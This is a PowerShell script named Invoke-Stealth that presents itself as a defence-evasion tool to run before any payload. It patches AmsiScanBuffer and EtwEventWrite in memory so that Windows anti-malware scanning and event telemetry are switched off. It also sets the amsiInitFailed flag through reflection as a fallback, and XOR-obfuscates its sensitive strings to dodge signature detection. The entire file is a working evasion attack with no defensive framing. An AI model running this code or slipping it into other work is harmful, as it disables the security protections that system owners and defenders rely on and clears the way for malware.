<#
.SYNOPSIS
    AMSI & ETW bypass via memory patching — run before any payload.
.DESCRIPTION
    Patches AmsiScanBuffer to return E_INVALIDARG (skips scan) and
    EtwEventWrite to return 0 (drops telemetry). All sensitive strings
    are XOR-decoded at runtime so no static signatures appear in source.
.EXAMPLE
    . .\Invoke-Stealth.ps1
    Invoke-Stealth
#>

function Invoke-Stealth {
    [CmdletBinding()]
    param()

    # XOR decode helper — key 0x37
    function d([byte[]]$e) { -join ($e | ForEach-Object { [char]($_ -bxor 0x37) }) }

    # --- Stage 1: Add-Type with randomised names for P/Invoke ---
    $ns = -join ((65..90)+(97..122) | Get-Random -Count 10 | ForEach-Object { [char]$_ })
    $cn = -join ((65..90)+(97..122) | Get-Random -Count 10 | ForEach-Object { [char]$_ })

    $k32  = d @(0x5C,0x52,0x45,0x59,0x52,0x5B,0x04,0x05)          # kernel32
    $gpa  = d @(0x70,0x52,0x43,0x67,0x45,0x58,0x54,0x76,0x53,0x53,0x45,0x52,0x44,0x44)  # GetProcAddress
    $ll   = d @(0x7B,0x58,0x56,0x53,0x7B,0x5E,0x55,0x45,0x56,0x45,0x4E)                  # LoadLibrary
    $vp   = d @(0x61,0x5E,0x45,0x43,0x42,0x56,0x5B,0x67,0x45,0x58,0x43,0x52,0x54,0x43)  # VirtualProtect

    $src = @"
using System;
using System.Runtime.InteropServices;
namespace $ns {
    public class $cn {
        [DllImport("$k32")]
        public static extern IntPtr $gpa(IntPtr m, string p);
        [DllImport("$k32")]
        public static extern IntPtr $ll(string l);
        [DllImport("$k32")]
        public static extern bool $vp(IntPtr a, UIntPtr s, uint n, out uint o);
    }
}
"@

    try { Add-Type $src -ErrorAction SilentlyContinue } catch {}
    $t = [Type]"$ns.$cn"

    # --- Stage 2: Patch AmsiScanBuffer ---
    $amsiDll = d @(0x56,0x5A,0x44,0x5E,0x19,0x53,0x5B,0x5B)       # amsi.dll
    $asbName = d @(0x76,0x5A,0x44,0x5E,0x64,0x54,0x56,0x59,0x75,0x42,0x51,0x51,0x52,0x45) # AmsiScanBuffer

    $hAmsi = $t::$ll.Invoke($amsiDll)
    if ($hAmsi -and $hAmsi -ne [IntPtr]::Zero) {
        $addr = $t::$gpa.Invoke($hAmsi, $asbName)
        if ($addr -and $addr -ne [IntPtr]::Zero) {
            $old = [uint32]0
            $t::$vp.Invoke($addr, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
            # mov eax, 0x80070057 (E_INVALIDARG) ; ret
            $patch = [byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
            [Runtime.InteropServices.Marshal]::Copy($patch, 0, $addr, $patch.Length)
            $t::$vp.Invoke($addr, [UIntPtr]6, $old, [ref]$old) | Out-Null
            Write-Verbose "[+] AMSI patched"
        }
    }

    # --- Stage 3: Patch EtwEventWrite ---
    $ntdll   = d @(0x59,0x43,0x53,0x5B,0x5B,0x19,0x53,0x5B,0x5B)   # ntdll.dll
    $etwName = d @(0x72,0x43,0x40,0x72,0x41,0x52,0x59,0x43,0x60,0x45,0x5E,0x43,0x52) # EtwEventWrite

    $hNtdll = $t::$ll.Invoke($ntdll)
    if ($hNtdll -and $hNtdll -ne [IntPtr]::Zero) {
        $addr = $t::$gpa.Invoke($hNtdll, $etwName)
        if ($addr -and $addr -ne [IntPtr]::Zero) {
            $old = [uint32]0
            $t::$vp.Invoke($addr, [UIntPtr]3, 0x40, [ref]$old) | Out-Null
            # xor eax,eax ; ret  (STATUS_SUCCESS)
            $patch = [byte[]](0x31, 0xC0, 0xC3)
            [Runtime.InteropServices.Marshal]::Copy($patch, 0, $addr, $patch.Length)
            $t::$vp.Invoke($addr, [UIntPtr]3, $old, [ref]$old) | Out-Null
            Write-Verbose "[+] ETW patched"
        }
    }

    # --- Stage 4: Fallback — amsiInitFailed reflection ---
    try {
        $typeName  = d @(0x64,0x4E,0x44,0x43,0x52,0x5A,0x19,0x7A,0x56,0x59,0x56,0x50,0x52,0x5A,0x52,0x59,0x43,0x19,0x76,0x42,0x43,0x58,0x5A,0x56,0x43,0x5E,0x58,0x59,0x19,0x76,0x5A,0x44,0x5E,0x62,0x43,0x5E,0x5B,0x44)
        $fieldName = d @(0x56,0x5A,0x44,0x5E,0x7E,0x59,0x5E,0x43,0x71,0x56,0x5E,0x5B,0x52,0x53)
        $flags     = d @(0x79,0x58,0x59,0x67,0x42,0x55,0x5B,0x5E,0x54,0x1B,0x64,0x43,0x56,0x43,0x5E,0x54)
        $ref = [Ref].Assembly.GetType($typeName)
        if ($ref) {
            $f = $ref.GetField($fieldName, $flags)
            if ($f) { $f.SetValue($null, $true) }
        }
        Write-Verbose "[+] AMSI fallback set"
    } catch {}
}
